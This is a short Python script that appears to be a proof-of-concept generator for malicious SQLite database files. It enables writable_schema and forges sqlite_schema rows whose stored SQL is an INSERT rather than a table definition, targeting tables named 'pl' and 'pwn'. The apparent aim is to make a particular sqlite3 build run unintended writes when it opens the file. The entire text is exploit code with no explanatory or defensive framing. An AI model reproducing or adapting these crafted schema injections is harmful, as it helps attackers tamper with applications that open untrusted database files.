import sys, os, sqlite3
sys.path.insert(0,'/tmp/xzone-write')
import gen_two as GT
CLI="/tmp/xzone-write/sqlite3_354"
def build(DB, rows):
    if os.path.exists(DB): os.remove(DB)
    GT.make_table(DB, "ft", 3, CLI)
    con = sqlite3.connect(DB)
    con.execute("CREATE VIEW pl AS SELECT NULL AS x WHERE 0")
    con.execute("CREATE VIEW pwn AS SELECT 1 AS z")
    con.execute("PRAGMA writable_schema=ON")
    mx = con.execute("SELECT max(rowid) FROM sqlite_schema").fetchone()[0]
    for i,(nm,sql) in enumerate(rows):
        con.execute("INSERT INTO sqlite_schema(rowid,type,name,tbl_name,rootpage,sql) VALUES(?,?,?,?,?,?)",
                    (mx+1+i,"table",nm,nm,2,sql))
    con.commit(); con.close()
A="CREATE TABLE IF NOT EXISTS pl(x)"
C="CREATE TABLE IF NOT EXISTS pwn AS SELECT 1 AS h"
B1="INSERT INTO pl VALUES(7)"
B3="INSERT INTO pwn VALUES(9)"
build("/tmp/xzone-write/f1.db",[("pl",A),("body",B1),("pwn",C)])
build("/tmp/xzone-write/f2.db",[("pl",A),("body",B3),("pwn",C)])
build("/tmp/xzone-write/f3.db",[("body",B1)])
build("/tmp/xzone-write/f4.db",[("pl",A),("pwn",C)])
